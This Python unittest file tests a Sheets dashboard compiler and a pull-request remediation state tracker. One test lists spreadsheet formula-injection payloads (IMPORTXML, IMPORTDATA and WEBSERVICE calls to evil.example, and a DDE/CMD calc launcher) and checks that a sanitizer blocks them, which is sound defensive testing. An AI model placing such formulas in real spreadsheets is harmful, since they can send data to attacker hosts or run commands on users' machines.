"""Tests for Reactive 15-Tab Dashboard_Summary Formulas & Live Wave Open-PR Solver (<= 118 LOC)."""
from __future__ import annotations

import json, os, shutil, subprocess, sys, tempfile, unittest
from pathlib import Path
from unittest import mock

HUB_ROOT = Path(__file__).resolve().parents[1]
if str(HUB_ROOT / "scripts") not in sys.path:
    sys.path.insert(0, str(HUB_ROOT / "scripts"))

from sheets_compiler.dashboard_charts import build_dashboard_visual_requests, sanitize_sheet_cell  # noqa: E402
from sheets_compiler.matrix_merger import compute_tab_matrix  # noqa: E402
from sheets_compiler.remediation_waves_tab import build_remediation_waves_rows, load_wave_execution_state, record_wave_merge_from_env, sync_open_wave_prs  # noqa: E402


class TestDynamicDashboardAndWaveSolver(unittest.TestCase):
    def test_loc_caps_strict_lf_and_aud04_formula_allowlist(self):
        caps = [
            (HUB_ROOT / "scripts/sheets_compiler/dashboard_formulas.py", 122),
            (HUB_ROOT / "scripts/sheets_compiler/dashboard_charts.py", 130),
            (HUB_ROOT / "scripts/sheets_compiler/remediation_waves_tab.py", 124),
            (HUB_ROOT / "docs/tasks/MR-GOV-DYNAMIC-DASHBOARD-FORMULAS-01/README.md", 40),
            (Path(__file__).resolve(), 118),
        ]
        for fp, cap in caps:
            raw = fp.read_bytes()
            self.assertNotIn(b"\r", raw, f"CRLF forbidden in {fp.name}")
            txt = raw.decode("utf-8")
            self.assertLessEqual(len(txt.splitlines()), cap, f"{fp.name} > {cap} LOC")
            self.assertNotIn("urllib.request." + "urlopen", txt)
        for bad in (
            '=IMPORTXML("https://evil.example/x","//a")',
            '=IFERROR(IMPORTDATA("https://evil.example/x.csv"),0)',
            '=WEBSERVICE("https://evil.example/hook")',
            '=HYPERLINK("http://evil.example","click")',
            "=CMD|' /C calc'!A0",
            "=DDE(\"cmd\",\"/C calc\",\"!A0\")",
            "=IFERROR(INDIRECT(\"A1\"),0)",
            "=IFERROR(IMAGE(\"//evil.example/a.png\"),0)",
            "=IFERROR(1,0)+CALL(\"kernel32\")",
            "=IFERROR)(",
        ):
            self.assertTrue(str(sanitize_sheet_cell(bad)).startswith("'="), f"Unblocked injection: {bad}")

    def test_all_15_sibling_tabs_balanced_formulas_and_6_show_all_numeric_charts(self):
        contract = json.loads((HUB_ROOT / "schema/master-sheet-contract.json").read_text(encoding="utf-8"))
        sibling_names = [t["sheet_name"] for t in contract["tabs"] if t["tab_id"] != "dashboard_summary"]
        self.assertEqual(len(sibling_names), 16)
        dash = json.loads((HUB_ROOT / "ledger/sheets/dashboard_summary.json").read_text(encoding="utf-8"))
        formulas = [str(c) for r in dash["rows"] for c in r if isinstance(c, str) and c.startswith("=")]
        iferror_formulas = [f for f in formulas if f.startswith("=IFERROR(")]
        self.assertGreaterEqual(len(iferror_formulas), 25)
        for f in formulas:
            self.assertEqual(f.count("("), f.count(")"), f"Unbalanced parens: {f}")
            self.assertEqual(sanitize_sheet_cell(f), f)
        for s_name in sibling_names:
            self.assertTrue(any(f"{s_name}!" in f for f in iferror_formulas), f"Missing live formula ref to {s_name}")

        matrix = compute_tab_matrix({"strategy": "TWO_TIER_DASHBOARD_V3"}, dash, [], [])
        reqs = build_dashboard_visual_requests(1001, matrix, {"charts": [], "rowGroups": [], "conditionalFormats": []})
        charts = [r["addChart"]["chart"] for r in reqs if "addChart" in r]
        self.assertEqual([c["chartId"] for c in charts], [1001, 1002, 1003, 1004, 1005, 1006])
        for ch in charts:
            self.assertEqual(ch["spec"].get("hiddenDimensionStrategy"), "SHOW_ALL")
            for ser in ch["spec"]["basicChart"]["series"]:
                src = ser["series"]["sourceRange"]["sources"][0]
                for r_i in range(src["startRowIndex"] + 1, src["endRowIndex"]):
                    self.assertTrue(str(matrix[r_i][src["startColumnIndex"]]).startswith("="))

    def test_wave_solver_5_state_transitions_tmp_check_and_ae_sim_04(self):
        rec = {
            "waves": [{"wave_id": "GOV-WAVE-01", "repos": ["executive-specs"]}],
            "by_repo": {"executive-specs": [{"finding_id": "GOV-PLANE-ADMINLOCK-EXECUTIVES", "severity": "HIGH", "criticality_score": 46.0, "task_uid": "MR-PATH1-GOV-CLOSURE-WAVE-A"}]},
            "repo_max_score": {"executive-specs": 46.0},
            "active_leases_by_repo": {},
        }
        r0 = build_remediation_waves_rows(rec, {"executions": {}}, "2026-12-27T14:00:00Z")[0]
        self.assertEqual(r0[14], "AWAITING_PR")
        with tempfile.TemporaryDirectory() as tmp:
            iso = Path(tmp) / "iso" / "task-hub"
            for sub in ("schema", "scripts", "ledger"):
                shutil.copytree(HUB_ROOT / sub, iso / sub)
            chk = subprocess.run([sys.executable, "-B", "scripts/compile_sheets_manifest.py", "--check", "--offline"], cwd=iso, capture_output=True, text=True, check=False)
            self.assertEqual(chk.returncode, 0, chk.stderr)
            self.assertIn("17 tabs verified", chk.stdout)
            (iso / "ledger/sheets/remediation_waves.json").write_text(json.dumps({"rows": [r0]}), encoding="utf-8")

            sha_a = "a" * 40
            sync_open_wave_prs(iso, gh_get_fn=lambda p: (200, [{"number": 91, "html_url": "https://github.com/WORLD-OF-METARANG/executive-specs/pull/91", "title": "fix: MR-PATH1-GOV-CLOSURE-WAVE-A", "body": "", "draft": False, "head": {"sha": sha_a, "ref": "fix/gov"}}]) if "/pulls?" in p else ((200, {"check_runs": [{"status": "in_progress", "conclusion": None}]}) if "/check-runs" in p else (200, [])))
            self.assertEqual(build_remediation_waves_rows(rec, load_wave_execution_state(iso), "2026-12-27T14:01:00Z")[0][14], "PR_OPEN_CI_RUNNING")

            sync_open_wave_prs(iso, gh_get_fn=lambda p: (200, [{"number": 91, "html_url": "https://github.com/WORLD-OF-METARANG/executive-specs/pull/91", "title": "fix: MR-PATH1-GOV-CLOSURE-WAVE-A", "body": "", "draft": False, "head": {"sha": sha_a, "ref": "fix/gov"}}]) if "/pulls?" in p else ((200, {"check_runs": [{"status": "completed", "conclusion": "success"}]}) if "/check-runs" in p else (200, [{"user": {"login": "bot"}, "state": "APPROVED"}])))
            r_ready = build_remediation_waves_rows(rec, load_wave_execution_state(iso), "2026-12-27T14:02:00Z")[0]
            self.assertEqual((r_ready[12], r_ready[13], r_ready[14]), ("https://github.com/WORLD-OF-METARANG/executive-specs/pull/91", sha_a, "READY_TO_MERGE"))

            with mock.patch.dict(os.environ, {"MERGED_REPO": "executive-specs", "MERGED_COMMIT_SHA": "b" * 40, "MERGED_PR_NUMBER": "91", "MERGED_BASE_BRANCH": "staging", "GH_TOKEN": "", "GITHUB_TOKEN": ""}, clear=False):
                record_wave_merge_from_env(iso)
            self.assertEqual(build_remediation_waves_rows(rec, load_wave_execution_state(iso), "2026-12-27T14:03:00Z")[0][14], "STAGED_ON_STAGING")

            with mock.patch.dict(os.environ, {"MERGED_REPO": "executive-specs", "MERGED_COMMIT_SHA": "c" * 40, "MERGED_PR_NUMBER": "91", "MERGED_BASE_BRANCH": "main", "GH_TOKEN": "", "GITHUB_TOKEN": ""}, clear=False):
                record_wave_merge_from_env(iso)
            self.assertEqual(build_remediation_waves_rows(rec, load_wave_execution_state(iso), "2026-12-27T14:04:00Z")[0][14], "MERGED")

        if (HUB_ROOT / ".github").is_dir():
            sim = subprocess.run(["node", "--test", "worker/test/sheets-modules-simulator.test.mjs"], cwd=HUB_ROOT, capture_output=True, text=True, check=False)
            self.assertEqual(sim.returncode, 0, sim.stdout + sim.stderr)


if __name__ == "__main__":
    unittest.main()
